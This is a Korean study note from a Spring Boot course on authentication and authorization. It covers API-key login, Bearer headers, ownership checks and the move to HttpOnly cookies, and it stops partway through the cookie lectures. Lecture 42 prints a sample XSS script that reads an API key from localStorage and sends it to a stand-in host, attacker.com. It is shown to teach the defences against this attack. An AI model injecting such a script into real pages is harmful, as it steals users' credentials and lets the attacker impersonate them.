# 스프링부트, 인증, 인가 - 1부(API KEY) 학습 노트

강의별로 "무엇을 했는지 / 왜 했는지 / 남은 문제"를 내 말로 정리한다.

## 1강 - 프로젝트 세팅
- JDK 25, Spring Boot 4.2.0, Gradle(Kotlin DSL)
- `git init -b main` → 원격 연결 → 001 커밋/태그

## 2강 - 기반 프로젝트 가져오기
- 기반 프로젝트(REST API 강의 068 태그)를 임시 브랜치(temp)에 `--allow-unrelated-histories` 로 병합
- 충돌 정리 원칙
  - Gradle Wrapper 는 내 것(1강) 유지
  - 소스/설정은 기반 프로젝트 것(--theirs) 사용
  - 로컬 DB 파일, 초기 테스트 파일은 삭제
- `git merge --squash temp` 로 기반 프로젝트의 커밋 이력은 버리고 "002" 커밋 하나로 합침

## 3강 - squash 를 안 했을 때의 정리법
- squash 없이 병합하면 기반 프로젝트의 커밋 이력이 내 리포에 섞인다.
- 정리하려면: 원격 리포 삭제/재생성 → `.git` 삭제 → 다시 `git init` → 현재 상태로 "002" 커밋 → force push
- 나는 2강에서 squash 로 병합했으므로 이력이 깔끔하다 → 별도 작업 불필요

## 4강 - 샘플 회원 5명
- 로그인 = 신분증 발급 / 인증 = 신분증으로 "누구인지" 확인 / 인가 = 신분증으로 "무엇을 할 수 있는지" 확인
- 로그인 하려면 회원가입 → 회원가입 하려면 회원 테이블 → Member 엔티티부터 만든다.
- 초기 데이터: system, admin, user1, user2, user3 (비번 모두 1234)
- 아직 username 중복체크 없음

## 5강 - 글/댓글에 작성자
- Post, PostComment 에 `@ManyToOne(fetch = LAZY) Member author`
  - LAZY: 글을 조회할 때마다 작성자까지 즉시 SELECT 하지 않도록 처음부터 지연로딩
- 아직 "요청자가 누구인지" 알 방법이 없어서 컨트롤러에서는 작성자를 user1 로 하드코딩 (임시)

## 6강 - DTO 에 작성자 정보
- PostDto: `authorId`, `authorName` 추가
- PostCommentDto: `authorId`, `authorName`, `postId` 추가
- `authorName` 은 `Member.getName()` (지금은 nickname) 을 쓴다.
- Postman 컬렉션: `postman/p-14175-3.postman_collection.json` (baseURL 변수)

## 7강 - DTO 스펙이 바뀌면 테스트도 바뀌어야 한다
- 응답에 필드가 추가됐으면 테스트에서도 그 필드를 검증해야 "스펙"이 고정된다.
- 단건/다건/작성 응답 모두에 authorId, authorName (댓글은 postId 까지) 검증 추가

## 8강 - DTO 에는 꼭 필요한 데이터만 (최소공개원칙)
- 댓글 DTO 에 `author`, `post` 엔티티를 통째로 넣으면
  - 필요 없는 정보까지 노출되고(보안), 응답이 커지고, LAZY 연관관계를 줄줄이 로딩하게 된다.
- 그래서 `authorId`, `authorName`, `postId` 처럼 "평평한" 값만 담는다.
- 특히 Member 엔티티를 응답에 그대로 내보내면 password 같은 것이 새어나갈 수 있다 → 절대 금지

## 9강 - username 파라미터 = 신분증 (1차 시도)
- `POST /api/v1/posts?username=user1` 처럼 요청자가 누구인지 알려준다.
- 메서드 파라미터 검증(`@NotBlank @Size`)이 동작하려면 컨트롤러에 `@Validated` 가 필요
  - 실패 시 `ConstraintViolationException` → GlobalExceptionHandler 에서 400-1 로 응답
- **문제: 사칭 가능** — user2 가 `username=user1` 만 보내면 user1 인 척 할 수 있다.

## 10강 - password 까지 받아서 사칭 차단
- `?username=user1&password=1234` → 비밀번호가 맞아야 작성 가능
- 해결: 비밀번호를 모르면 사칭할 수 없다.
- 남은 문제
  - 오류 응답이 통일되지 않는다
    - 없는 username → NoSuchElementException → 404-1 "해당 데이터가 존재하지 않습니다."
    - 틀린 password → IllegalArgumentException → 처리기가 없어서 500
  - 매 요청마다 username/password 를 보내야 한다.
  - 클라이언트(앱/브라우저)가 username/password 를 저장하고 있어야 한다.

## 11강 - 오류 응답 통일 (ServiceException)
- `ServiceException(resultCode, msg)` 하나로 실패를 표현
  - 없는 회원 → `401-1 존재하지 않는 회원입니다.`
  - 틀린 비번 → `401-2 비밀번호가 일치하지 않습니다.`
- GlobalExceptionHandler 에서 처리
  1. 처음엔 `ResponseEntity` 로 감싸서 상태코드 지정
  2. 최종적으로는 `HttpServletResponse.setStatus()` 로 직접 지정하고 RsData 를 그대로 반환
     (`@RestControllerAdvice` 라서 반환값이 바로 JSON 이 됨)
- 해결: 오류 메세지 형식 통일
- 남은 문제: 매 요청마다 username/password 전송, 클라이언트에 username/password 저장

## 12강 - 왜 굳이 ServiceException 을 만들었나
- IllegalArgumentException, NoSuchElementException 같은 기존 예외는 "메세지"만 담는다.
- 클라이언트는 메세지 문자열이 아니라 **resultCode** 로 분기해야 안정적이다. (메세지는 바뀔 수 있음)
- ServiceException 은 resultCode 를 담을 수 있으므로
  - 상태코드(401) + 세부코드(-1, -2) 를 서버가 의도한 대로 내려줄 수 있다.
  - 핸들러 하나로 모든 비즈니스 실패를 같은 형식으로 응답한다.

## 13강 - 지금까지 총정리
- 서버(스프링부트)는 **금붕어**다. 요청끼리 기억하지 못하므로 스스로 사용자를 구분할 수 없다.
- 그래서 **모든 요청에 "누가 보냈는지" = 인증정보(신분증)** 가 들어 있어야 한다.
- 지금 신분증 = username/password
  - 로그인 시 앱이 username/password 를 저장해 두고, 매 요청마다 실어 보내야 한다.
- 단점
  - 매 요청마다 개인정보(username/password)가 네트워크를 오간다.
  - 앱(클라이언트)이 username/password 를 저장하고 있다.
- 다음 단계: 신분증을 username/password 대신 **API KEY** 로 바꾼다.

## 14강 - 회원에게 apiKey
- `Member.apiKey` = 가입 시 `UUID.randomUUID()` 로 발급 (36자)
- `username`, `apiKey` 모두 `@Column(unique = true)`
  - apiKey 로 회원을 "하나" 찾아야 하므로 중복되면 안 된다.
- 주의: ddl-auto=update 라서 기존 db_dev 에 이미 회원이 있다면 apiKey 가 null 인 채로 남는다 → db_dev 파일 삭제 후 재시작

## 15강 - 글 작성은 이제 apiKey 로 인증
- `POST /api/v1/posts?apiKey=...`
  - `@NotBlank @Size(min = 30, max = 50) String apiKey`
  - 없으면 400-1, 못 찾으면 `401-1 존재하지 않는 apiKey 입니다.`
  - apiKey 주인이 곧 글 작성자(actor)
- 해결된 것
  - 매 요청마다 username/password → apiKey 만 보내면 됨
  - 클라이언트에 username/password 대신 apiKey 저장
- apiKey 가 유출되는 것도 문제지만, username/password 가 유출되는 것보다는 낫다.
- Postman: 컬렉션 변수 `apiKey` 에 user1 의 apiKey 를 넣고 "글 > 작성" 요청
  - 확인용: H2 콘솔(`/h2-console`)에서 `select username, api_key from member;`

## 16강 - apiKey 라고 탈취가 더 어려워지는 건 아니다
- 네트워크/클라이언트에서 훔칠 수 있다는 점은 username/password 와 똑같다.
- 다만 **피해 규모가 작아진다**
  - 비밀번호는 다른 사이트에서도 재사용하는 경우가 많다 → 유출되면 다른 서비스까지 위험
  - apiKey 는 이 서비스 전용 랜덤 값 → 유출돼도 이 서비스에 한정, 재발급(교체)하면 끝

## 17강 - apiKey 는 외워서 쓸 수 없다
- 사람은 `user1 / 1234` 는 기억하지만 `3f1c...-...` 같은 UUID 는 못 외운다.
- 해결 예정: username/password 로 **로그인** 하면 서버가 apiKey 를 돌려주도록 구조 개선 (18강~)
  - 사람은 username/password 만 기억하고, 앱이 받은 apiKey 를 저장해서 이후 요청에 사용

## 1~17강 문제 해결 현황
| 문제 | 상태 |
| --- | --- |
| 사칭이 가능하다 | 해결 (10강 password → 15강 apiKey) |
| 오류 메세지가 통일되지 않는다 | 해결 (11강 ServiceException) |
| 매 요청마다 username/password 를 포함해야 한다 | 해결 (15강 apiKey) |
| 클라이언트에 username/password 가 저장된다 | 해결 (15강 apiKey) |
| apiKey 는 외워서 쓰기 어렵다 | 미해결 → 로그인 기능으로 해결 예정 |

## 18강 - 로그인 전에 회원가입부터
- 17강의 남은 문제: apiKey 는 외울 수 없다 → 로그인(username/password)하면 apiKey 를 돌려주자 (20강)
- 로그인하려면 회원이 있어야 하므로 `POST /api/v1/members` 회원가입부터 만든다.
- 테스트를 먼저 작성하고(실패), 그 다음 구현해서 통과시킨다.
- 중복 username → `ServiceException("409-1", "이미 존재하는 아이디입니다.")` → 409 Conflict
  - `ifPresent(_ -> throw)` : 값이 "있으면" 예외 (orElseThrow 는 "없으면" 예외)
  - ServiceException 처리기 하나로 409 도 처리된다 (12강에서 말한 장점)
- 응답은 `MemberDto(id, createDate, modifyDate, name)` → username/password/apiKey 는 노출하지 않는다.
- 남은 문제: 중복 체크가 컨트롤러에 있어서 서비스의 join 을 직접 호출하면 체크를 건너뛴다 (19강)

## 19강 - 중복 체크를 컨트롤러에서 서비스로 (리팩토링)
- 18강 구조의 문제: 중복 체크가 컨트롤러에만 있으면 서비스의 join 을 직접 부르는 곳(BaseInitData, 다른 서비스, 테스트)은 체크를 건너뛴다.
- "아이디 중복 금지"는 HTTP 와 무관한 업무 규칙 → 서비스(`MemberService.join`)에 둔다.
  - 컨트롤러: 요청 받기, 입력 형식 검증(@NotBlank, @Size), 응답 만들기
  - 서비스: 업무 규칙
- 서비스에서 던진 ServiceException 은 컨트롤러를 그대로 통과해 GlobalExceptionHandler 가 409 로 응답한다.
- 리팩토링 = 동작은 그대로, 구조만 개선 → 18강 컨트롤러 테스트를 고치지 않아도 통과

## 20강 - 로그인 기능
- 17강 문제(apiKey 는 외울 수 없다) 해결
  - 사람은 username/password 만 기억 → `POST /api/v1/members/login` → 서버가 apiKey 를 돌려줌
  - 앱이 apiKey 를 저장해 두고 이후 요청에 사용 → username/password 는 로그인할 때 한 번만 오간다.
- 응답: `200-1 {name}님 환영합니다.`, `data = { item: MemberDto, apiKey }`
  - 아무것도 새로 만들지 않으므로 201 이 아니라 200, `@Transactional(readOnly = true)`
  - MemberDto 는 범용 회원 정보라 apiKey 를 넣지 않는다. apiKey 는 비밀번호로 본인임을 증명한 로그인 응답에서만 준다.
    (회원가입 응답에도 apiKey 는 없다 → apiKey 는 로그인할 때 받는다)
- 실패: 없는 아이디 `401-1`, 틀린 비밀번호 `401-2` (HTTP 상태코드는 둘 다 401)
- GET 이 아니라 POST: 비밀번호가 URL(브라우저 기록, 서버 로그)에 남지 않도록 body 에 담는다.

## 21강 - Postman 컬렉션 변수 apiKey
- 컬렉션 변수: 컬렉션 전체가 같이 쓰는 값(`{{baseURL}}`, `{{apiKey}}`) → 한 곳만 바꾸면 모든 요청에 반영
- 회원 폴더 추가: 회원가입, 로그인 (apiKey 를 얻기 전 요청이므로 apiKey 를 붙이지 않음)
- 글/댓글의 모든 요청에 `?apiKey={{apiKey}}` 추가 ("모든 요청에 신분증" 원칙, 이후 인가에서 사용)
  - 지금 apiKey 를 확인하는 건 글 작성뿐. 나머지 API 는 모르는 쿼리 파라미터를 무시하므로 오류 없음
- 사용법: 로그인 → 응답의 data.apiKey 복사 → 컬렉션 Variables 의 apiKey 에 붙여넣고 저장 → 요청
- 남은 불편: 다른 회원으로 바꿀 때마다 수동으로 복사/붙여넣기 해야 한다 (22강에서 자동화)

## 22강 - 로그인하면 Postman apiKey 변수 자동 갱신
- Post Response Script: 응답을 받은 직후 실행되는 JavaScript (요청의 Scripts 탭 → Post-response)
- 로그인 요청에 스크립트 추가
  - `pm.response.code !== 200` 이면 바로 return → 로그인 실패 시 기존 apiKey 를 덮어쓰지 않는다.
  - `pm.response.json()?.data?.apiKey` : data 가 null 이어도 오류 대신 undefined
  - `pm.collectionVariables.set("apiKey", apiKey)` 로 컬렉션 변수 갱신
- 이제 다른 회원으로 바꾸려면 로그인 요청만 다시 보내면 된다.

## 23강 - 인증정보는 Authorization 헤더에
- HTTP 헤더 = 키-값 쌍(해시맵). 이름은 대소문자 구분 안 함. 예: `Content-Type`, `Authorization`
- `?apiKey=`(URL) 대신 `Authorization: Bearer {apiKey}` 헤더
  - URL 은 브라우저 기록/서버 로그/공유 링크에 남는다 → 신분증을 URL 에 두지 않는다.
  - URL 은 "무엇을", 헤더는 "누가". Authorization 은 HTTP 표준 자리
- Bearer = "소지자" → 토큰을 가진 사람이 누구든 접근 가능 (훔치면 그대로 쓸 수 있다)
- 스프링: `@RequestHeader(value = "Authorization", required = false) @NotBlank String authorization`
  - `"Bearer "` 를 떼어낸 나머지(`substring("Bearer ".length())`)가 apiKey
- 응답
  - 헤더 없음 → `400-1 authorization-NotBlank-must not be blank` (예전 방식 `?apiKey=` 도 헤더가 없으니 400-1)
  - Bearer 형식 아님 → `401-2`
  - 없는 apiKey → `401-1`
- Postman 은 아직 `?apiKey=` 로 보내서 글 작성이 400 → 24강에서 Authorization 탭으로 변경

## 24강 - Postman Authorization 탭에서 Bearer Token
- 23강 이후 서버는 헤더만 보므로 Postman 의 `?apiKey={{apiKey}}` 를 모두 제거
- Headers 탭에 직접 쓰지 않고 Authorization 탭 → Type: Bearer Token, Token: `{{apiKey}}`
  - `Bearer ` 접두사를 Postman 이 붙여준다 (오타 위험 없음)
  - 컬렉션에 한 번 설정 → 각 요청은 "Inherit auth from parent" 로 상속
  - 회원가입/로그인은 No Auth (apiKey 를 받기 전 요청), "작성 - wrong apiKey" 만 일부러 틀린 키
- 전체 흐름: 로그인(22강 스크립트가 apiKey 변수 갱신) → 요청(24강 Bearer 자동) → 서버가 헤더에서 apiKey 로 회원 확인(23강)

## 18~24강 문제 해결 현황
| 문제 | 상태 |
| --- | --- |
| apiKey 는 외워서 쓰기 어렵다 | 해결 (20강 로그인) |
| Postman 에서 회원을 바꿀 때마다 apiKey 수동 복사 | 해결 (22강 Post Response Script) |
| apiKey 가 URL 에 남는다 | 해결 (23강 Authorization 헤더) |
| 댓글 작성 등 나머지 API 는 아직 인증/인가 없음 | 미해결 |

## 25강 - Authorization 헤더가 아예 없을 때
- `@RequestHeader("Authorization")` 는 기본이 `required = true`
  - 헤더가 없으면 컨트롤러 메서드에 들어가기도 전에 스프링이 `MissingRequestHeaderException` 을 던진다.
  - 핸들러가 없으면 스프링 기본 에러 응답이 나가서 RsData 형식이 깨진다.
- GlobalExceptionHandler 에 `MissingRequestHeaderException` 핸들러 추가
  - 다른 검증 오류와 같은 `필드-코드-메세지` 형식: `Authorization-NotBlank-Required request header 'Authorization' ...`
  - 응답코드 `400-1`
- 23강의 `required = false` + `@NotBlank` 방식과 비교: 그때는 null 로 들어와서 @NotBlank 가 잡았다. 이제는 "헤더 없음"은 예외 핸들러, "헤더는 있는데 빈 값"은 @NotBlank 가 잡는다.

## 26강 - Postman 인증정보 상속
- 요청 → 폴더 → 컬렉션 순서로 상속 ("Inherit auth from parent")
  - 요청에 개별 설정이 있으면 그게 최우선, 없으면 폴더, 폴더도 없으면 컬렉션
- 이 프로젝트의 설정 (24강에서 이미 이 구조로 만들어 둠)
  - 컬렉션: Bearer Token `{{apiKey}}` → 모든 요청의 기본값
  - 회원/글/댓글 폴더: 상속
  - 회원가입, 로그인: No Auth (apiKey 를 받기 전 요청)
  - 글 "작성 - wrong apiKey": 요청 수준에서 일부러 틀린 Bearer Token
- 장점: 인증 방식이나 토큰 변수가 바뀌어도 컬렉션 한 곳만 고치면 된다.

## 27강 - 글 수정할 때 인증 + 권한체크
- 핵심: 글 수정도 열쇠(apiKey)를 받아 누구인지 확인하고, 본인 글이 아니면 `403-1 글 수정 권한이 없습니다.`
- 인증 = "너 누구야?" (열쇠로 회원 찾기, 실패하면 401)
- 인가(권한체크) = "너 이거 해도 돼?" (작성자와 같은 사람인지, 아니면 403)
- 같은 사람인지는 `actor.equals(post.getAuthor())` 로 비교
  - 글의 작성자는 필요할 때 불러오는(LAZY) 대리 객체라서, 같은 회원이어도 기존 equals 는 false 가 될 수 있었다.
  - BaseEntity.equals 를 "같은 종류 + 같은 id 면 같다" 로 고쳐서 해결

## 28강 - 글 삭제할 때도 권한체크
- 핵심: 글 삭제도 열쇠로 누구인지 확인하고, 본인 글이 아니면 `403-1 글 삭제 권한이 없습니다.`
- 왜: 삭제는 되돌릴 수 없어서 수정보다 더 막아야 한다.
- 27강(수정)과 같은 코드가 또 복사됨 → 31~33강에서 Rq 로 모은다.

## 29강 - 댓글 작성자는 열쇠의 주인
- 핵심: 댓글을 쓸 때 임시로 고정했던 user1 대신, 열쇠(apiKey)의 주인이 작성자가 된다.
- 왜: 누가 쓰든 user1 로 기록되면 작성자 정보가 거짓이 된다. 이후 댓글 수정/삭제 권한체크(30강)의 기준도 작성자다.
- 테스트는 일부러 user2 로 작성 → 응답의 작성자가 user2 인지 확인
- 댓글 컨트롤러에도 @Validated 추가 (헤더 @NotBlank 검사가 동작하도록, 글 컨트롤러와 동일)

## 30강 - 댓글 수정/삭제 권한체크
- 핵심: 댓글 수정/삭제도 열쇠로 누구인지 확인하고, 본인 댓글이 아니면 `403-1 댓글 수정(삭제) 권한이 없습니다.`
- 왜: 29강에서 작성자를 제대로 기록했으니, 이제 그 작성자만 고치거나 지울 수 있게 막는다.
- 이제 글/댓글의 쓰기·수정·삭제 5곳 모두에 같은 열쇠 확인 코드가 복사돼 있다 → 31강부터 Rq 로 모은다.

## 31강 - Rq 클래스 추가 (요청마다 새로 만들어지는 도우미)
- 핵심: 컨트롤러마다 반복되는 "요청 관련 일"을 모아둘 Rq 를 만들고, 요청이 올 때마다 새로 만들어지게 했다.
- 왜: 열쇠 확인 코드가 5곳에 복사돼 있다. 한 곳에 모으려면 "지금 요청을 보낸 사람"을 알려줄 도우미가 필요하다.
  - 요청한 사람은 요청마다 다르므로, 도우미도 요청마다 따로 있는 게 자연스럽다.
- 실험: 글 다건조회를 3번 요청하고 찍어 보니
  - memberService : 3번 모두 같은 번호 → 앱 전체에 1개 (기본 방식)
  - rq : 3번 모두 다른 번호 → 요청마다 새로 만들어진다
- getActor() 는 아직 null. 33강에서 열쇠 확인 코드를 옮겨 채운다.

## 32강 - 한 요청 안에서는 rq 가 계속 같은 객체
- 핵심: 요청 1번 안에서 rq 를 여러 번 써도 새로 만들어지지 않는다. 요청이 바뀔 때만 새 rq 가 생긴다.
- 왜 컨트롤러(앱 전체에 1개)에 한 번 넣은 rq 가 요청마다 바뀔까?
  - 컨트롤러에 들어간 rq 는 진짜 Rq 가 아니라 "대리 객체"(`Rq$$SpringCGLIB$$0`)
  - 대리 객체는 쓸 때마다 "지금 요청의 진짜 Rq" 를 찾아서 연결해 준다.
- 실험 (요청 2번, 각 요청에서 rq 를 2번 출력)
  - 1번째 요청: `Rq@57ee0e2a`, `Rq@57ee0e2a` → 같은 요청 안에서는 같다
  - 2번째 요청: `Rq@54d16e56`, `Rq@54d16e56` → 요청이 바뀌면 다르다
  - rq.getClass() → `Rq$$SpringCGLIB$$0` (대리 객체)
- 브라우저에서 새로고침 2번 = 서로 다른 요청 2개
- 실험 코드(출력, rq 필드)는 정리해서 제거

## 33강 - 열쇠 확인 코드를 Rq 로 옮기기
- 핵심: 컨트롤러 5곳에 복사돼 있던 열쇠 확인 코드를 `rq.getActor()` 한 곳으로 모았다.
- 왜: 같은 코드가 5곳에 있으면 고칠 때 5곳을 다 고쳐야 하고, 하나라도 빠뜨리면 버그가 된다.
- Rq 는 요청(HttpServletRequest)에서 직접 Authorization 헤더를 꺼낸다 → 컨트롤러 메서드에서 헤더 파라미터가 사라짐
- 응답코드 정리 (강의 기준으로 통일)
  - 헤더 없음/빈 값 → `401-1 Authorization 헤더가 존재하지 않습니다.` (예전엔 400-1)
  - Bearer 형식 아님 → `401-2 Authorization 헤더가 Bearer 형식이 아닙니다.`
  - 없는 열쇠 → `401-3 API 키가 유효하지 않습니다.` (예전엔 401-1)
  - 열쇠가 없는 건 "요청 형식이 틀림(400)" 이 아니라 "누군지 모름(401)" 이 더 맞다.
- 동작은 그대로, 구조만 개선(리팩토링) → 응답코드가 바뀐 테스트 4개만 수정

## 34강 - Rq 의 역할
- 핵심: Rq 는 컨트롤러들이 공통으로 하는 "요청/응답 관련 일"을 모아두는 곳이다. (코드 변경 없음)
- 왜 서비스가 아니라 Rq 인가?
  - 헤더, 쿠키처럼 요청(HTTP)에 붙어 있는 정보를 다루는 일은 컨트롤러 쪽 일이다.
  - 서비스는 HTTP 를 몰라야 한다 → 서비스는 "회원 찾기" 같은 업무만, Rq 는 "요청에서 열쇠 꺼내서 회원 찾아오기"
- 앞으로 Rq 에 들어갈 것: 지금 요청한 회원, 쿠키 읽기/만들기, 헤더 읽기 등 (2부 쿠키 강의에서 추가)

## 35강 - Rq 에서 @RequestScope 빼기
- 핵심: Rq 를 요청마다 새로 만들지 않고 앱 전체에 1개만 둬도 된다.
- 왜 괜찮나?
  - Rq 가 들고 있는 req(요청)는 스프링이 넣어준 대리 객체 → 쓸 때마다 "지금 처리 중인 요청"으로 연결된다. (32강 rq 와 같은 원리)
  - Rq 는 요청별 값을 자기 필드에 저장하지 않고 읽기만 한다 → 요청끼리 섞이지 않는다.
- 장점: 요청마다 Rq 를 만들고 버리는 일이 없어진다.
- 비유: Rq 는 호텔 직원, req 는 "지금 응대 중인 손님 카드키로 바뀌는 마법 카드키"
- 주의: Rq 에 `private Member loginMember;` 처럼 요청별 값을 저장하기 시작하면 섞일 수 있다 → 그때는 다시 @RequestScope
- 실험: user1, user2 열쇠로 동시에 글 작성 40번 → user1 열쇠 20번 모두 유저1, user2 열쇠 20번 모두 유저2 (섞이지 않음)

## 36강 - 권한체크를 글/댓글 클래스 안으로
- 핵심: "본인 것인지 확인" 코드를 컨트롤러에서 빼서 Post, PostComment 안에 넣었다.
  - `post.checkActorCanModify(actor)`, `post.checkActorCanDelete(actor)` (댓글도 같은 이름)
- 왜: "누가 이 글을 고칠 수 있나" 는 글의 규칙이다. 규칙은 그 주인(글)이 직접 갖고 있는 게 자연스럽다.
  - 나중에 "관리자도 삭제 가능" 같은 규칙이 생겨도 글 클래스 한 곳만 고치면 된다.
- 업무 규칙(비즈니스 로직)을 둘 수 있는 곳: 서비스, 엔티티(글/댓글 같은 클래스)
- 인증 = "너 누구야?" (Rq), 인가 = "너 이거 해도 돼?" (엔티티)
- 응답코드: 수정 권한 없음 `403-1`, 삭제 권한 없음 `403-2` 로 구분

## 37강 - 열쇠 없이 요청하면 "로그인 후 이용해주세요."
- 핵심: 인증정보가 없을 때 응답을 `401-1 로그인 후 이용해주세요.` 로 바꾸고 테스트로 확인
- 왜: "Authorization 헤더가 존재하지 않습니다." 는 개발자 말투다. 사용자에게 필요한 건 "무엇을 하면 되는지" 다.
- 권한/인증 체크는 테스트를 꼼꼼하게
  - 입력값 검사(@NotBlank 등)는 스프링이 해주므로 버그 날 확률이 낮다.
  - 인증/권한 체크는 개발자가 직접 짠 코드라 실수할 확률이 크다 → 실패 경우마다 테스트를 만든다.

## 38강 - 글 인증/권한 실패 테스트 추가
- 핵심: 남(user3)의 열쇠로 1번 글(작성자 user1)을 수정/삭제하면 막히는지 테스트로 확인
  - 수정 → `403-1 1번 글 수정 권한이 없습니다.`, 삭제 → `403-2 1번 글 삭제 권한이 없습니다.`
  - 막힌 뒤 글이 그대로 남아 있는지도 확인
- 왜: 권한 체크는 직접 짠 코드라 실수하기 쉽다. "되는 경우"뿐 아니라 "막혀야 하는 경우"도 테스트해야 한다.
- 메시지에 몇 번 글인지(`%d번`) 넣어 어떤 글에서 막혔는지 알 수 있게 했다. (댓글도 동일)
- "틀린 열쇠 → 401-3" 테스트는 33강에서 이미 만들어 둠 (글 작성, 존재하지 않는 apiKey)

## 39강 - 댓글 권한 실패 테스트 추가
- 핵심: 남(user3)의 열쇠로 1번 댓글(작성자 user1)을 수정/삭제하면 막히는지 테스트로 확인
  - 수정 → `403-1 1번 댓글 수정 권한이 없습니다.`, 삭제 → `403-2 1번 댓글 삭제 권한이 없습니다.`
  - 막힌 뒤 댓글이 그대로 남아 있는지도 확인
- 왜: 38강(글)과 같은 이유. 막혀야 하는 경우를 테스트로 남겨 두면, 나중에 코드를 고치다 권한 체크가 빠져도 바로 알 수 있다.

## 40강 - 내 정보 API
- 핵심: `GET /api/v1/members/me` → 열쇠의 주인 정보를 돌려준다. `200-1 {이름}님의 정보입니다.`
- 왜: 앱은 열쇠만 저장하고 있다. 화면에 "유저1님" 처럼 내 이름을 띄우려면 열쇠로 내가 누구인지 물어볼 곳이 필요하다.
- 구현은 `rq.getActor()` 한 줄 → 33강에서 모아 둔 덕분에 인증 코드가 필요 없다.
- 열쇠 없이 요청 → `401-1 로그인 후 이용해주세요.`
- 내 정보라도 password, apiKey 는 응답에 넣지 않는다 (최소공개원칙, 테스트로 확인)
- 테스트를 먼저 만들고(실패 확인) 구현 → 통과
- Postman: 회원 폴더에 "내 정보" 요청 추가 (인증은 컬렉션 Bearer {{apiKey}} 상속)

## 25~40강 정리 (1부 끝: API KEY 방식)
- 인증(너 누구야?): 요청 헤더 `Authorization: Bearer {apiKey}` → `rq.getActor()`
  - 없음 401-1, Bearer 아님 401-2, 틀린 열쇠 401-3
- 인가(너 이거 해도 돼?): 글/댓글 스스로 판단 → `checkActorCanModify/Delete`
  - 수정 403-1, 삭제 403-2
- Rq: 컨트롤러들이 공통으로 하는 요청 관련 일을 모아둔 도우미 (요청 객체가 대리 객체라 Rq 는 1개로 충분)
- 남은 문제: 앱(브라우저)이 열쇠를 어디에 어떻게 보관하나? → 2부: HTTP ONLY 쿠키

# 2부 - HTTP ONLY 쿠키

## 41강 - 브라우저는 열쇠를 어디에 보관하나
- 핵심: 브라우저(프론트)는 로그인으로 받은 apiKey 를 로컬 스토리지에 저장해 두고, 요청마다 헤더에 붙인다. (코드 변경 없음)
- 왜 로컬 스토리지?
  - 일반 변수에 두면 새로고침/페이지 이동/브라우저 재시작 때 사라진다 → 매번 다시 로그인
  - 로컬 스토리지는 브라우저에 계속 남는다 → 로그인 상태 유지
- 인증정보는 모든 요청마다 직접 붙여야 한다
  ```js
  const apiKey = localStorage.getItem("apiKey");
  await fetch("http://localhost:8080/api/v1/posts/1", {
      headers: { Authorization: `Bearer ${apiKey}` }
  });
  ```
- 확인: 크롬 개발자 도구 → Application 탭 → Local Storage
- 다음 강의 예고: 로컬 스토리지는 자바스크립트로 누구나 읽을 수 있다 → XSS 로 열쇠를 훔칠 수 있다

## 42강 - XSS 공격
- 핵심: XSS = 남이 쓴 글 속에 숨긴 스크립트가, 그 글을 보는 다른 사람의 브라우저에서 실행되는 공격 (코드 변경 없음)
- 왜 위험한가: 41강처럼 열쇠를 로컬 스토리지에 두면, 숨겨진 스크립트가 열쇠를 꺼내 해커 서버로 보낼 수 있다.
  ```html
  안녕하세요. 이번 겨울 너무 좋네요!! ^ ^
  <script>
    const apiKey = localStorage.getItem('apiKey');
    if (apiKey) new Image().src = `https://attacker.com/steal?apiKey=${apiKey}`;
  </script>
  ```
- 막는 방법: 글 내용을 "글자 그대로" 보여주기 (HTML 이스케이프 → `<script>` 가 실행되지 않고 글자로 보임)
  - 타임리프 `th:text`, `[[...]]` / 리액트 `{content}` → 기본으로 막아 줌
  - 타임리프 `th:utext`, `[(...)]` / 리액트 `dangerouslySetInnerHTML` → 막지 않음 (HTML 그대로 실행)
- 그런데 게시글 본문은 굵게/색상 등 꾸미기 때문에 일부러 HTML 을 허용하는 경우가 많다 → 그만큼 위험
- 필터링을 해도 허점이 있을 수 있다 → "XSS 는 언젠가 뚫릴 수 있다" 고 보고, 뚫려도 열쇠는 못 훔치게 하는 게 2부의 목표

## 43강 - XSS 로 열쇠를 훔치는 시나리오
- 핵심: 필터링에 허점이 하나만 있어도, 로그인한 채로 그 글을 본 모든 회원의 열쇠가 해커에게 넘어간다. (코드 변경 없음)
- 흐름
  1. 지금: 열쇠를 로컬 스토리지에 저장 중
  2. "본문에 이미지/스타일 허용" 요구 → 필터링을 넣고 HTML 이스케이프를 끔
  3. 해커가 필터링 허점을 이용해 스크립트를 숨긴 5번 글 작성
  4. 로그인 전 11번 회원이 봄 → 스크립트는 실행되지만 훔칠 열쇠가 없음
  5. 로그인한 1, 7, 9번 회원이 봄 → 각자의 열쇠가 해커 서버로 전송
  6. 해커는 1, 7, 9번 회원인 척(사칭) 글 쓰기/수정/삭제 가능
- 왜 중요: 피해자는 글을 "보기만" 했다. 아무것도 누르지 않아도 털린다.
- 해결 방향: 자바스크립트가 아예 열쇠를 꺼낼 수 없는 곳에 보관 → HttpOnly 쿠키 (44~46강)

## 44강 - 쿠키는 요청할 때 자동으로 따라간다
- 핵심: 쿠키에 넣어 둔 값은 브라우저가 요청할 때마다 알아서 `Cookie` 헤더에 붙여 보낸다. (코드 변경 없음)
- 로컬 스토리지는 매번 꺼내서 직접 붙여야 한다.
  ```js
  // 쿠키: 알아서 붙음 (프론트/백 주소가 다르면 credentials: "include" 필요)
  await fetch("http://localhost:8080/api/v1/posts/1", { credentials: "include" });

  // 로컬 스토리지: 직접 꺼내서 붙여야 함
  const apiKey = localStorage.getItem("apiKey");
  await fetch("http://localhost:8080/api/v1/posts/1", {
      headers: { Authorization: `Bearer ${apiKey}` }
  });
  ```
- 쿠키 vs 로컬 스토리지
  - 서버가 만들 수 있나: 쿠키 O (`Set-Cookie` 응답 헤더) / 로컬 스토리지 X
  - 요청에 자동으로 붙나: 쿠키 O / 로컬 스토리지 X
  - 자바스크립트로 읽을 수 있나: 쿠키 O (단, HttpOnly 쿠키는 X) / 로컬 스토리지 O
  - 크기: 쿠키 4KB / 로컬 스토리지 5~10MB
  - 만료: 쿠키는 기간 설정 가능 / 로컬 스토리지는 지울 때까지

## 45강 - 쿠키 직접 테스트
- 핵심: 쿠키를 한 번 만들어 두면, 그 뒤 요청에는 브라우저가 `Cookie` 헤더를 알아서 붙인다. (코드 변경 없음)
- 직접 해 본 실험 (앱을 띄우고 브라우저 콘솔에서)
  ```js
  await fetch("/api/v1/posts/1?step=before");   // 쿠키 만들기 전
  document.cookie = "myCookie=hello; path=/";     // 쿠키 만들기
  await fetch("/api/v1/posts/1?step=after");    // 쿠키 만든 후 (헤더는 안 건드림)
  ```
  - 서버가 받은 요청 헤더 (요청 상세 로그로 확인)
    - before: Cookie 헤더 없음
